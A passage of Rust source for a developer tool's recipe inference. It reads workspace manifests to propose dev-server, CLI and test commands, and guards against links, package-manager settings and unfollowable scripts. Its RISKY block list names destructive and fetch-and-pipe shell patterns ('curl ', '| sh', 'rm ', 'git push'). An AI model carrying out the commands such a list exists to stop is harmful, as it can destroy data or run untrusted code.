//! Run recipes (#1310, slice A): what a workspace builds, and how to see it.
//!
//! [`infer`] reads a workspace tree and names zero or more recipes, each with
//! a kind, a command or a target, the folder it runs in, the port it is
//! expected on and the evidence it came from. It only reads files (a
//! `package.json`, a `Cargo.toml`, a `pyproject.toml`, a shebang line), never
//! runs anything, and is conservative: no script whose text does more than
//! start a server, and no install step folded into a command. An install is a
//! recipe's separate `setup`, shown before it runs and run only with the
//! user's yes.
//!
//! A chosen recipe is kept as `.octopush/run.json` ([`RUN_FILE`], the small
//! [`RunFile`] schema), which Run mode reads as the default ([`load_saved`]).
//!
//! Nothing here has an execution path of its own ([`exec`]): a static site
//! is served by the in-process, read-only [`preview`] server on loopback; a
//! dev server starts through the background-command path of #1160
//! (`talk_procs::TalkProcs::start`); a CLI or a test run goes through the
//! normal command path (`chat_engine::run_confined`). Every command first
//! meets [`gate`]: the conversation's mode, the mission's sandbox and
//! ship-nothing rules, the secret guard and the command check.

pub mod compose;
pub mod exec;
mod grammar;
pub mod preview;

use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use serde_json::Value;

use crate::permissions::{Decision, PolicyCtx, ToolCall};
use crate::talk_procs::Posture;

use grammar::{safe_name, safe_relative, sample_port, GRAMMAR_VERSION};
pub use grammar::{parse_command, Call, Parsed, Scope};

/// Where a workspace keeps its chosen recipe, relative to its root.
pub const RUN_FILE: &str = ".octopush/run.json";
/// The schema version [`RunFile`] writes and reads.
pub const SCHEMA_VERSION: u32 = 1;
/// What a command names the port it gets as (#1219). Replaced by the number
/// before the command is checked and run ([`with_port`]), so the checks read
/// a plain command.
pub const PORT_PLACEHOLDER: &str = "$OCTOPUSH_PORT";
/// The evidence a saved recipe carries: one the user chose in Octopush.
pub const SAVED_EVIDENCE: &str = "You chose it in Octopush; it is kept in .octopush/run.json";
/// The evidence a recipe the user chose carries while what it runs can't be
/// fully resolved: it is never taken as saved.
pub const CHOSEN_UNRESOLVED_EVIDENCE: &str =
    "You chose it in Octopush, but Octopush can't resolve everything it runs, so it asks for your yes every time";
/// The evidence a recipe the repo's own `.octopush/run.json` holds carries,
/// until the user chooses it here.
pub const SUGGESTED_EVIDENCE: &str =
    "Suggested by the repo's .octopush/run.json and not chosen in Octopush yet: read the line before you run it";
/// Where the app keeps, per workspace, the fingerprint of the recipe the
/// user chose (`app_meta`, outside the repo).
pub const CONFIRMED_KEY_PREFIX: &str = "run_recipe:confirmed:";
/// Where the app keeps, per workspace, when the user chose that recipe
/// (Unix seconds, `app_meta`): the Welcome screen's Recent line says
/// "kept yesterday" from it (#1321).
pub const KEPT_AT_KEY_PREFIX: &str = "run_recipe:kept_at:";

/// The longest command or setup line a recipe may hold.
const MAX_COMMAND: usize = 1000;
/// Files larger than this aren't read for inference.
const MAX_READ: u64 = 1024 * 1024;
/// The most folders one level down that inference looks at.
const MAX_SUBDIRS: usize = 40;
/// The most recipes inference names.
const MAX_RECIPES: usize = 12;
/// Folders inference never looks into.
const SKIP_DIRS: &[&str] = &["node_modules", "target", "dist", "build", "out", "vendor", "coverage", "venv", "__pycache__"];

/// What a workspace builds, as far as Octopush can tell.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum RecipeKind {
    /// An HTML page with no build tooling, served by the preview server.
    Static,
    /// A web app's `dev` or `start` script, run in the background on the
    /// workspace's port.
    WebDev,
    /// A command-line program, run once with `--help`.
    Cli,
    /// The project's test runner.
    Tests,
    /// Nothing Octopush knows how to run.
    Unknown,
}

impl RecipeKind {
    /// Where it sorts among a workspace's recipes: what can be looked at first.
    fn rank(self) -> u8 {
        match self {
            RecipeKind::WebDev => 0,
            RecipeKind::Static => 1,
            RecipeKind::Cli => 2,
            RecipeKind::Tests => 3,
            RecipeKind::Unknown => 4,
        }
    }

    /// Whether it runs a command (rather than serving files or nothing).
    pub fn runs_command(self) -> bool {
        matches!(self, RecipeKind::WebDev | RecipeKind::Cli | RecipeKind::Tests)
    }
}

/// A named port: today only the workspace's own.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum NamedPort {
    /// `OCTOPUSH_PORT`: the first port of the workspace's block (#1219).
    Workspace,
}

/// The port a recipe serves on: `"workspace"`, or a number.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(untagged)]
pub enum RecipePort {
    Fixed(u16),
    Named(NamedPort),
}

/// The workspace's own port.
pub const WORKSPACE_PORT: RecipePort = RecipePort::Named(NamedPort::Workspace);

/// One way to see what a workspace builds.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Recipe {
    pub kind: RecipeKind,
    /// What it is, in a few words ("Vite dev server").
    #[serde(default)]
    pub label: String,
    /// What it runs (web-dev, cli, tests). May name [`PORT_PLACEHOLDER`].
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub command: Option<String>,
    /// The page a static site opens on, relative to `cwd`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub target: Option<String>,
    /// The folder it runs in or serves, relative to the workspace root.
    #[serde(default = "dot")]
    pub cwd: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub port: Option<RecipePort>,
    /// An install step that runs first, only with the user's yes.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub setup: Option<String>,
    /// What it was inferred from, one short line each.
    #[serde(default)]
    pub evidence: Vec<String>,
    /// The package scripts its line runs, each as `name: body`: the script
    /// it names and the lifecycle scripts around it (`predev`, `postdev`,
    /// an install's `postinstall`…), which the line alone doesn't show.
    /// Read from the package at report time, never kept in `run.json`.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub also_runs: Vec<String>,
    /// It runs a project file (`node scripts/x.js`, `./build.sh`): what it
    /// does is up to that code, so the dialog says "runs project code".
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub runs_project_code: bool,
    /// The package manager's settings its line reads (`.npmrc`, `.yarnrc.yml`,
    /// `.pnpmfile.cjs`, `packageManager`, the lockfile), secrets redacted.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub reads: Vec<String>,
    /// It reaches a package manager, so the user's own global settings
    /// (`~/.npmrc` and the like) apply too, unread: the dialog says so.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub uses_package_manager: bool,
    /// What its lines may fetch from the network before or while they run,
    /// in words (Maven or Gradle dependencies, NuGet packages, Python
    /// packages, gems, Composer packages, Docker images). Read from its
    /// lines at report time, never kept in `run.json`. A recipe that
    /// downloads is never run without its confirm step.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub downloads: Vec<String>,
    /// The [`fingerprint`] of what it runs as the report showed it. Start
    /// and save take it back and refuse on a mismatch ([`check_print`]), so
    /// what runs or is remembered is what the dialog showed.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub print: Option<String>,
}

fn dot() -> String {
    ".".to_string()
}

impl Recipe {
    fn new(kind: RecipeKind, label: impl Into<String>, cwd: &str) -> Self {
        Recipe {
            kind,
            label: label.into(),
            command: None,
            target: None,
            cwd: cwd.to_string(),
            port: None,
            setup: None,
            evidence: Vec::new(),
            also_runs: Vec::new(),
            runs_project_code: false,
            reads: Vec::new(),
            uses_package_manager: false,
            downloads: Vec::new(),
            print: None,
        }
    }

    fn command(mut self, command: impl Into<String>) -> Self {
        self.command = Some(command.into());
        self
    }

    fn because(mut self, why: impl Into<String>) -> Self {
        self.evidence.push(why.into());
        self
    }

    /// What a workspace gets when nothing can be inferred.
    pub fn unknown() -> Self {
        Recipe::new(RecipeKind::Unknown, "Nothing Octopush can run yet", ".").because(
            "No HTML page, package.json scripts, Cargo.toml, pyproject.toml, setup.py, main.go, pom.xml, Gradle build, \
             .NET project, manage.py, Rails app, index.php, compose file or script with a shebang at the workspace root \
             or one folder down",
        )
    }
}

// ─── Reading the tree ───────────────────────────────────────────────

/// A file's text when it is a plain file (never a link) under [`MAX_READ`],
/// read with `O_NOFOLLOW` ([`read_plain`]).
fn read_small(path: &Path) -> Option<String> {
    String::from_utf8(read_plain(path, Some(MAX_READ))?).ok()
}

/// A plain file's bytes, at most `max` of them, or `None`: missing, a link,
/// not a regular file, larger, or unreadable. It is opened with
/// `O_NOFOLLOW` (and `O_NONBLOCK`) and checked again on the open file, so a
/// link swapped in after the first check fails to open, and the bytes read
/// are the file's own, never what a link points at.
fn read_plain(path: &Path, max: Option<u64>) -> Option<Vec<u8>> {
    use std::io::Read;
    if !std::fs::symlink_metadata(path).ok()?.file_type().is_file() {
        return None;
    }
    let mut options = std::fs::OpenOptions::new();
    options.read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK);
    }
    let file = options.open(path).ok()?;
    let meta = file.metadata().ok()?;
    if !meta.is_file() || max.is_some_and(|max| meta.len() > max) {
        return None;
    }
    let mut bytes = Vec::new();
    file.take(max.map_or(u64::MAX, |max| max + 1)).read_to_end(&mut bytes).ok()?;
    if max.is_some_and(|max| bytes.len() as u64 > max) {
        return None;
    }
    Some(bytes)
}

/// Why `path` isn't plain, or `None` (missing or plain): a link, with
/// what it points at (escaped, so the text shown is the text there), or not
/// a regular file (`file`) or folder. Reads, runs nothing.
fn not_plain(path: &Path, file: bool) -> Option<String> {
    let kind = std::fs::symlink_metadata(path).ok()?.file_type();
    if kind.is_symlink() {
        let target = std::fs::read_link(path)
            .map(|t| t.display().to_string().escape_debug().to_string())
            .unwrap_or_else(|_| "somewhere Octopush can't read".to_string());
        return Some(format!("is a link to {target}"));
    }
    match file {
        true if !kind.is_file() => Some("is not a regular file".to_string()),
        false if !kind.is_dir() => Some("is not a plain folder".to_string()),
        _ => None,
    }
}

/// Whether `path` is a plain file, not a link.
fn is_file(path: &Path) -> bool {
    std::fs::symlink_metadata(path).is_ok_and(|m| m.file_type().is_file())
}

/// Whether `path` is a plain folder, not a link.
fn is_dir(path: &Path) -> bool {
    std::fs::symlink_metadata(path).is_ok_and(|m| m.file_type().is_dir())
}

/// `rel` joined with `name`, as a recipe's `cwd`. Pure.
fn join_rel(rel: &str, name: &str) -> String {
    match (rel, name) {
        (".", "") => ".".to_string(),
        (".", n) => n.to_string(),
        (r, "") => r.to_string(),
        (r, n) => format!("{r}/{n}"),
    }
}

/// A place as evidence names it: "at the workspace root", "in site". Pure.
fn place(rel: &str) -> String {
    if rel == "." {
        "at the workspace root".to_string()
    } else {
        format!("in {rel}")
    }
}

/// The folders one level down that inference may look at, by name.
fn subdirs(root: &Path) -> Vec<String> {
    let Ok(entries) = std::fs::read_dir(root) else { return Vec::new() };
    let mut names: Vec<String> = entries
        .filter_map(Result::ok)
        .filter(|e| e.file_type().is_ok_and(|t| t.is_dir()))
        .filter_map(|e| e.file_name().to_str().map(str::to_string))
        .filter(|n| safe_name(n) && !SKIP_DIRS.contains(&n.as_str()))
        .collect();
    names.sort();
    names.truncate(MAX_SUBDIRS);
    names
}

/// The recipes `root` holds: its own, and, when it names nothing to look at
/// (no web app, page or program), those of the folders one level down. A
/// workspace with none gets [`Recipe::unknown`]. Reads, never runs.
pub fn infer(root: &Path) -> Vec<Recipe> {
    let mut found = infer_dir(root, ".");
    if !found.iter().any(|r| matches!(r.kind, RecipeKind::WebDev | RecipeKind::Static | RecipeKind::Cli)) {
        for name in subdirs(root) {
            found.extend(infer_dir(&root.join(&name), &name));
        }
    }
    // Every recipe meets the one scope check ([`recipe_run`]), whatever its
    // command: one that isn't resolved (a line or a body outside the forms,
    // project package-manager settings, a link in scope) or is risky is
    // never offered on its own.
    let mut withheld: Option<String> = None;
    found.retain(|r| {
        let run = recipe_run(root, r);
        let own_line = || run.unfollowed.iter().find(|(name, _)| name.is_empty()).map(|(_, why)| format!("its line runs {why}"));
        if let Some(why) = run
            .pm_config
            .as_ref()
            .map(|file| format!("{file} has package-manager settings that can change what runs or where"))
            .or_else(|| run.links.first().cloned())
            .or_else(own_line)
        {
            withheld.get_or_insert(why);
        }
        run.resolved() && risky_scripts(&run).is_none()
    });
    found.sort_by_key(|r| r.kind.rank());
    found.truncate(MAX_RECIPES);
    if found.is_empty() {
        let mut unknown = Recipe::unknown();
        if let Some(file) = withheld {
            unknown.evidence = vec![format!(
                "{file}, so Octopush doesn't offer a recipe on its own: choose one in .octopush/run.json, or run it yourself in a terminal"
            )];
        }
        found.push(unknown);
    }
    found
}

/// The recipes one folder holds (`rel` from the workspace root).
fn infer_dir(dir: &Path, rel: &str) -> Vec<Recipe> {
    let mut out = Vec::new();
    let pkg = read_small(&dir.join("package.json")).and_then(|t| serde_json::from_str::<Value>(&t).ok()).filter(Value::is_object);
    let cargo = read_small(&dir.join("Cargo.toml")).and_then(|t| t.parse::<toml::Table>().ok());
    let pyproject = read_small(&dir.join("pyproject.toml")).and_then(|t| t.parse::<toml::Table>().ok());
    if let Some(pkg) = &pkg {
        let pm = NodeRunner::of(dir, pkg);
        out.extend(node_web(dir, rel, pkg, pm));
        out.extend(node_bin(dir, rel, pkg, pm));
        out.extend(node_tests(rel, pkg, pm));
    }
    if !out.iter().any(|r| r.kind == RecipeKind::WebDev) {
        out.extend(static_site(dir, rel, pkg.as_ref()));
    }
    if let Some(cargo) = &cargo {
        out.extend(cargo_recipes(dir, rel, cargo));
    }
    out.extend(python_recipes(dir, rel, pyproject.as_ref()));
    out.extend(python_web(dir, rel, pyproject.as_ref()));
    out.extend(go_recipes(dir, rel));
    out.extend(jvm_recipes(dir, rel));
    out.extend(dotnet_recipes(dir, rel));
    out.extend(rails_recipe(dir, rel));
    out.extend(php_recipe(dir, rel));
    out.extend(compose_recipe(dir, rel));
    let manifest = pkg.is_some()
        || cargo.is_some()
        || pyproject.is_some()
        || !out.is_empty()
        || ["setup.py", "go.mod", "main.go", "index.html", "pom.xml", "build.gradle", "build.gradle.kts", "manage.py", "Gemfile", "composer.json"]
            .iter()
            .any(|f| is_file(&dir.join(f)));
    if !manifest {
        out.extend(lone_script(dir, rel));
    }
    out
}

// ─── Node ───────────────────────────────────────────────────────────

/// A web framework or server a `package.json` can name: its package, the
/// label of its dev server, the programs its scripts start it with, and
/// whether those take `--port`.
struct Framework {
    package: &'static str,
    label: &'static str,
    programs: &'static [&'static str],
    takes_port: bool,
}

/// Most specific first: SvelteKit, Astro and Nuxt depend on Vite too.
const FRAMEWORKS: &[Framework] = &[
    Framework { package: "next", label: "Next.js dev server", programs: &["next"], takes_port: true },
    Framework { package: "nuxt", label: "Nuxt dev server", programs: &["nuxt", "nuxi"], takes_port: true },
    Framework { package: "astro", label: "Astro dev server", programs: &["astro"], takes_port: true },
    Framework { package: "@sveltejs/kit", label: "SvelteKit dev server", programs: &["vite"], takes_port: true },
    Framework { package: "@remix-run/dev", label: "Remix dev server", programs: &["remix"], takes_port: false },
    Framework { package: "vitepress", label: "VitePress dev server", programs: &["vitepress"], takes_port: true },
    Framework { package: "@docusaurus/core", label: "Docusaurus dev server", programs: &["docusaurus"], takes_port: true },
    Framework { package: "gatsby", label: "Gatsby dev server", programs: &["gatsby"], takes_port: true },
    Framework { package: "@angular/cli", label: "Angular dev server", programs: &["ng"], takes_port: true },
    Framework { package: "@vue/cli-service", label: "Vue CLI dev server", programs: &["vue-cli-service"], takes_port: true },
    Framework { package: "react-scripts", label: "Create React App dev server", programs: &["react-scripts"], takes_port: false },
    Framework { package: "parcel", label: "Parcel dev server", programs: &["parcel"], takes_port: true },
    Framework { package: "webpack-dev-server", label: "webpack dev server", programs: &["webpack", "webpack-dev-server"], takes_port: true },
    Framework { package: "@11ty/eleventy", label: "Eleventy dev server", programs: &["eleventy"], takes_port: false },
    Framework { package: "vite", label: "Vite dev server", programs: &["vite"], takes_port: true },
    Framework { package: "express", label: "Express server", programs: &[], takes_port: false },
    Framework { package: "fastify", label: "Fastify server", programs: &[], takes_port: false },
    Framework { package: "koa", label: "Koa server", programs: &[], takes_port: false },
    Framework { package: "hono", label: "Hono server", programs: &[], takes_port: false },
];

/// Words that do more than start a server, run tests or print a usage:
/// a script, a lifecycle script or a program whose name holds one is never
/// proposed, and never started from a recipe. Lowercase. One list for
/// script bodies and program names.
pub const RISKY: &[&str] = &[
    "rm ", "rm\t", "rimraf", "git push", "git reset", "git clean", "git checkout", "push", "publish", "deploy",
    "release", "sudo", "curl ", "wget ", "| sh", "|sh", "| bash", "|bash", "migrate", "seed", "drop ", "kill",
    "destroy", "delete", "nuke", "wipe", "upload", "uninstall",
];

/// The risky word `text` (a script, a program's name) holds, if any. A
/// program named `rm` counts too. Pure.
pub fn risky(text: &str) -> Option<&'static str> {
    let lower = text.to_ascii_lowercase();
    if lower == "rm" {
        return Some("rm");
    }
    RISKY.iter().find(|w| lower.contains(*w)).copied()
}

/// How deep scripts may call scripts before Octopush stops following them
/// (and refuses to run the recipe, since it can't show all it runs).
pub const MAX_SCRIPT_DEPTH: usize = 8;

/// What a recipe's line runs besides what it says: the package scripts it
/// starts, the scripts those call, and the project files any of them run.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ScriptRun {
    /// Each package script, as (name, body), in the order they are reached.
    pub scripts: Vec<(String, String)>,
    /// Project files an interpreter is given by a script or the line itself
    /// (`node scripts/x.js`), relative to the recipe's folder. Each is hashed.
    pub files: Vec<String>,
    /// Declared tools a script or the line itself starts (`vite`, `tsc`):
    /// they load the project's own files and settings.
    pub tools: Vec<String>,
    /// A script or the line itself is a fixed Rust, Go or Python line
    /// (`cargo test`, `go run . --help`, `uv run pytest`): the project's
    /// own code, built and run by its toolchain.
    pub fixed: bool,
    /// The folders a fixed line serves from (`-t public`), relative to the
    /// recipe's folder: none may be reached through a link.
    pub dirs: Vec<String>,
    /// What its fixed lines may fetch from the network, in words.
    pub downloads: Vec<&'static str>,
    /// Its line is `docker compose up`: the compose files are read and
    /// checked ([`compose::read`]).
    pub compose: bool,
    /// Scripts call scripts past [`MAX_SCRIPT_DEPTH`]: not followed to the end.
    pub too_deep: bool,
    /// Scripts whose body chains commands with `&&`: shown whole, and the
    /// recipe runs project code.
    pub shell: Vec<String>,
    /// Scripts whose body isn't one of the forms Octopush follows
    /// ([`parse_command`]), and why; an empty name is the recipe's own line. Such a recipe is
    /// never offered automatically nor taken as saved, and every script of
    /// the package is listed and checked ([`every`](Self::every)).
    pub unfollowed: Vec<(String, &'static str)>,
    /// One body or line couldn't be resolved, so every script of the
    /// package, and of every other `package.json` in the workspace (named
    /// `name (path/package.json)`), is in [`scripts`](Self::scripts).
    pub every: bool,
    /// The workspace has more `package.json` files than the scan reads
    /// ([`MAX_PACKAGES`], [`MAX_SCAN_DIRS`]): not every script could be
    /// listed and checked.
    pub scan_cut: bool,
    /// Project package-manager settings that can change what its calls run
    /// or where ([`pm_config`]): the file that has them. The recipe fails closed.
    pub pm_config: Option<String>,
    /// When [`every`](Self::every): each `package.json` the workspace scan
    /// found, by its path from the root, so its folder's files are all
    /// fingerprinted ([`scope_dirs`]).
    pub packages: Vec<String>,
    /// Files and folders in scope that a package manager would read through
    /// while Octopush can't show or hash them ([`odd_files`]): a link, with
    /// what it points at, something that isn't a regular file, or a
    /// `package.json` it can't read. The recipe fails closed and isn't run.
    pub links: Vec<String>,
    /// Files in scope whose text holds a character that can hide what it
    /// says ([`hidden_in_scope`]): a script in a `package.json` (one the
    /// line reaches is refused outright, [`risky_scripts`]), or a settings
    /// or hook file. The recipe fails closed: shown, confirmed every time.
    pub hidden: Vec<String>,
}

impl ScriptRun {
    /// Whether what it runs is up to project code: a file, a declared tool,
    /// a toolchain's fixed line, a chained line, or something it can't follow.
    pub fn runs_project_code(&self) -> bool {
        !self.files.is_empty() || !self.tools.is_empty() || self.fixed || !self.shell.is_empty() || !self.resolved()
    }

    /// Add the files and tools `parsed` names.
    fn take(&mut self, parsed: &Parsed) {
        self.fixed |= parsed.fixed;
        self.compose |= parsed.compose;
        for dir in &parsed.dirs {
            if !self.dirs.contains(dir) {
                self.dirs.push(dir.clone());
            }
        }
        for what in &parsed.downloads {
            if !self.downloads.contains(what) {
                self.downloads.push(what);
            }
        }
        for file in &parsed.files {
            if !self.files.contains(file) {
                self.files.push(file.clone());
            }
        }
        for tool in &parsed.tools {
            if !self.tools.contains(tool) {
                self.tools.push(tool.clone());
            }
        }
    }

    /// Whether everything it runs could be resolved: no body or line Octopush
    /// can't follow, and no project package-manager settings in the way.
    /// Only then is a recipe offered automatically or taken as saved.
    pub fn resolved(&self) -> bool {
        self.unfollowed.is_empty() && self.pm_config.is_none() && self.links.is_empty() && self.hidden.is_empty()
    }
}

/// The `package.json` fields whose values say where a dependency comes from.
const SPEC_FIELDS: &[&str] = &["dependencies", "devDependencies", "optionalDependencies", "peerDependencies"];
/// The fields that redirect what a dependency resolves to.
const REDIRECT_FIELDS: &[&str] = &["overrides", "resolutions", "pnpm"];

/// Whether `spec` takes a package from the registry by a version, a range
/// or a tag (`^6.0.0`, `>=1 <2`, `latest`): it starts with a letter, a
/// digit or one of `^~<>=*`, holds only those, digits, letters, spaces and
/// `. | - +`, and doesn't end as an archive (a local file to a package
/// manager). A path, a link, an alias, a URL or a workspace isn't one. Pure.
fn plain_spec(spec: &Value) -> bool {
    let Some(spec) = spec.as_str() else { return false };
    let archive = [".tgz", ".tar", ".gz"].iter().any(|end| spec.to_ascii_lowercase().ends_with(end));
    spec.starts_with(|c: char| c.is_ascii_alphanumeric() || "^~<>=*".contains(c))
        && !archive
        && spec.chars().all(|c| c.is_ascii_alphanumeric() || " .^~<>=|*-+".contains(c))
}

/// Whether every text in `value`, however nested, is a [`plain_spec`]. Pure.
fn plain_specs(value: &Value) -> bool {
    match value {
        Value::Object(map) => map.values().all(plain_specs),
        Value::Array(list) => list.iter().all(plain_specs),
        Value::String(_) => plain_spec(value),
        _ => true,
    }
}

impl Scope {
    /// What `pkg`, the `package.json` of a recipe's folder, declares for the
    /// grammar ([`parse_command`]): its scripts with a body; the
    /// dependencies and dev dependencies it takes from the registry by a
    /// plain version ([`plain_spec`]) in **every** field that names them
    /// ([`SPEC_FIELDS`]: a package manager may prefer the optional or peer
    /// entry), none when the package redirects what its dependencies
    /// resolve to ([`REDIRECT_FIELDS`]), since a tool of theirs could be
    /// the project's own unshown code; and whether an install would take
    /// any package from outside the registry (a dependency in any field, or
    /// a redirect, that isn't plain). No package declares nothing. Pure.
    pub fn of(pkg: Option<&Value>) -> Self {
        let Some(pkg) = pkg else { return Self::default() };
        let scripts = pkg.get("scripts").and_then(Value::as_object);
        let scripts = scripts.map(|m| m.keys().filter(|name| node_script(pkg, name).is_some()).cloned().collect()).unwrap_or_default();
        let fields = || SPEC_FIELDS.iter().filter_map(|key| pkg.get(*key));
        let plain_everywhere = |name: &str| fields().filter_map(|field| field.get(name)).all(plain_spec);
        let redirected = REDIRECT_FIELDS.iter().any(|key| pkg.get(*key).is_some());
        let deps = ["dependencies", "devDependencies"]
            .iter()
            .filter(|_| !redirected)
            .filter_map(|key| pkg.get(*key).and_then(Value::as_object))
            .flat_map(|m| m.keys())
            .filter(|name| plain_everywhere(name))
            .cloned()
            .collect();
        // A dependency field that isn't a map of names is read as not plain.
        let local_install = fields().any(|field| !field.is_object() || !plain_specs(field))
            || REDIRECT_FIELDS.iter().filter_map(|key| pkg.get(*key)).any(|value| !plain_specs(value));
        Self { scripts, deps, local_install }
    }
}

/// Settings files a package manager reads from the project.
const PM_SETTINGS: &[&str] = &[".npmrc", ".yarnrc", ".yarnrc.yml"];
/// Files whose presence changes what a package manager runs or where.
const PM_HOOK_FILES: &[&str] = &[".pnpmfile.cjs", ".pnpmfile.mjs", "pnpm-workspace.yaml", ".env.yarn"];
/// Files bound by digest and never shown: they can hold secrets.
const HASHED_ONLY: &[&str] = &[".env.yarn"];

/// Every folder a package manager reads project settings from for a recipe:
/// the workspace root, each folder between it and the recipe's folder, and
/// that folder, as (folder, its path from the root with a trailing `/`, or
/// nothing for the root). npm reads `.npmrc` up the tree, and yarn and pnpm
/// walk up for theirs. Pure but for joining paths.
pub fn config_dirs(root: &Path, recipe: &Recipe) -> Vec<(PathBuf, String)> {
    let mut dirs = vec![(root.to_path_buf(), String::new())];
    if recipe.cwd != "." {
        let (mut dir, mut at) = (root.to_path_buf(), String::new());
        for part in recipe.cwd.split('/') {
            dir.push(part);
            at.push_str(part);
            at.push('/');
            dirs.push((dir.clone(), at.clone()));
        }
    }
    dirs
}

/// The project package-manager settings that can change what a recipe's
/// package-manager calls run or where, as the file that has them, or
/// `None`: an `.npmrc`, `.yarnrc` or `.yarnrc.yml` with any setting (a
/// comment or a blank line isn't one), a `.pnpmfile.cjs` or `.mjs`, a
/// `pnpm-workspace.yaml`, or a `workspaces` field in `package.json`, in any
/// folder from the workspace root down to the recipe's ([`config_dirs`]).
/// A settings file that is a link, or too large to read, counts. The user's
/// own global settings (`~/.npmrc` and the like) apply too and aren't read:
/// a stated limit. Reads, runs nothing.
pub fn pm_config(root: &Path, recipe: &Recipe) -> Option<String> {
    for (dir, at) in config_dirs(root, recipe) {
        for name in PM_SETTINGS {
            let path = dir.join(name);
            let Ok(meta) = std::fs::symlink_metadata(&path) else { continue };
            let setting = |t: String| {
                t.lines().any(|l| {
                    let l = l.trim();
                    !l.is_empty() && !l.starts_with('#') && !l.starts_with(';')
                })
            };
            if !meta.file_type().is_file() || read_small(&path).is_none_or(setting) {
                return Some(format!("{at}{name}"));
            }
        }
        if let Some(name) = PM_HOOK_FILES.iter().find(|n| std::fs::symlink_metadata(dir.join(n)).is_ok()) {
            return Some(format!("{at}{name}"));
        }
        if package_in(&dir).is_some_and(|p| p.get("workspaces").is_some()) {
            return Some(format!("{at}package.json (its workspaces)"));
        }
    }
    None
}

/// Follow `calls` (and an install) in `pkg`: each script with its
/// `pre<name>` and `post<name>` (npm and yarn 1 run them; pnpm and newer
/// yarn may), then what its body starts, `depth` levels deep. A script is
/// judged as it runs: its body with the words the call hands it
/// ([`Call::args`]), by the one parser ([`parse_command`]), so a word passed
/// down can't turn a followed body into another command. What the parser
/// accepts is what is followed; what it doesn't is recorded
/// ([`ScriptRun::unfollowed`]). An install counts every script of the
/// package as reached: it runs more than the documented hooks
/// (`prepublish`, `dependencies`, pnpm's `pnpm:devPreinstall`…). `judged`
/// holds each (script, what ran) already judged, which also ends a cycle.
fn follow(pkg: &Value, scope: &Scope, calls: &[Call], install: bool, depth: usize, run: &mut ScriptRun, judged: &mut Vec<(String, String)>) {
    let mut reached: Vec<(String, String)> = Vec::new();
    for call in calls {
        reached.extend([
            (format!("pre{}", call.script), String::new()),
            (call.script.clone(), call.args.join(" ")),
            (format!("post{}", call.script), String::new()),
        ]);
    }
    if install {
        reached.extend(scope.scripts.iter().map(|name| (name.clone(), String::new())));
    }
    for (name, args) in reached {
        let Some(body) = node_script(pkg, &name) else { continue };
        let runs = if args.is_empty() { body.to_string() } else { format!("{body} {args}") };
        if judged.iter().any(|(n, r)| *n == name && *r == runs) {
            continue;
        }
        if depth >= MAX_SCRIPT_DEPTH {
            run.too_deep = true;
            return;
        }
        judged.push((name.clone(), runs.clone()));
        if !run.scripts.iter().any(|(n, _)| *n == name) {
            run.scripts.push((name.clone(), body.to_string()));
        }
        match parse_command(&runs, scope) {
            Err(why) => {
                if !run.unfollowed.contains(&(name.clone(), why)) {
                    run.unfollowed.push((name, why));
                }
            }
            Ok(parsed) => {
                if body.contains('&') && !run.shell.contains(&name) {
                    run.shell.push(name);
                }
                run.take(&parsed);
                follow(pkg, scope, &parsed.calls, parsed.install, depth + 1, run, judged);
            }
        }
    }
}

/// What couldn't be followed could start any script: every script of `pkg`
/// counts as reached, so all are listed, judged and checked.
fn add_every_script(pkg: &Value, scope: &Scope, run: &mut ScriptRun, judged: &mut Vec<(String, String)>) {
    run.every = true;
    follow(pkg, scope, &[], true, 0, run, judged);
}

/// What `recipe`'s own lines (its setup, then its command, a sample port
/// in the placeholder's place, [`sample_port`]) start in `pkg`, its folder's `package.json`:
/// judged by the one parser and followed ([`follow`]); and why a line
/// isn't followed, if one isn't. When a line or a reached body isn't
/// followed, every script of the package is listed. Pure.
fn reached(pkg: Option<&Value>, recipe: &Recipe) -> (ScriptRun, Option<&'static str>) {
    let scope = Scope::of(pkg);
    let mut run = ScriptRun::default();
    let mut judged = Vec::new();
    let mut why = None;
    for line in [recipe.setup.as_deref(), recipe.command.as_deref()].into_iter().flatten() {
        // The line is judged with a sample port in the placeholder's place,
        // which may stand only where the real port changes nothing else.
        match sample_port(line).and_then(|line| parse_command(&line, &scope)) {
            Ok(parsed) => {
                run.take(&parsed);
                if let Some(pkg) = pkg {
                    follow(pkg, &scope, &parsed.calls, parsed.install, 0, &mut run, &mut judged);
                }
            }
            Err(e) => {
                why.get_or_insert(e);
            }
        }
    }
    if let Some(pkg) = pkg.filter(|_| why.is_some() || !run.unfollowed.is_empty()) {
        add_every_script(pkg, &scope, &mut run, &mut judged);
    }
    (run, why)
}

/// The most `package.json` files the workspace scan reads.
pub const MAX_PACKAGES: usize = 50;
/// The most folders the workspace scan opens.
pub const MAX_SCAN_DIRS: usize = 2000;
/// How deep the workspace scan goes.
const MAX_SCAN_DEPTH: usize = 6;

/// Every `package.json` in the workspace, by its path from the root, in a
/// bounded, sorted scan that never enters `node_modules`, a hidden folder,
/// another skipped folder ([`SKIP_DIRS`]) or a link. `true` when the scan
/// stopped at a bound before it saw everything.
pub fn workspace_packages(root: &Path) -> (Vec<(String, Value)>, bool) {
    let mut found = Vec::new();
    let mut queue = std::collections::VecDeque::from([(root.to_path_buf(), String::new(), 0usize)]);
    let mut opened = 0usize;
    while let Some((dir, rel, depth)) = queue.pop_front() {
        opened += 1;
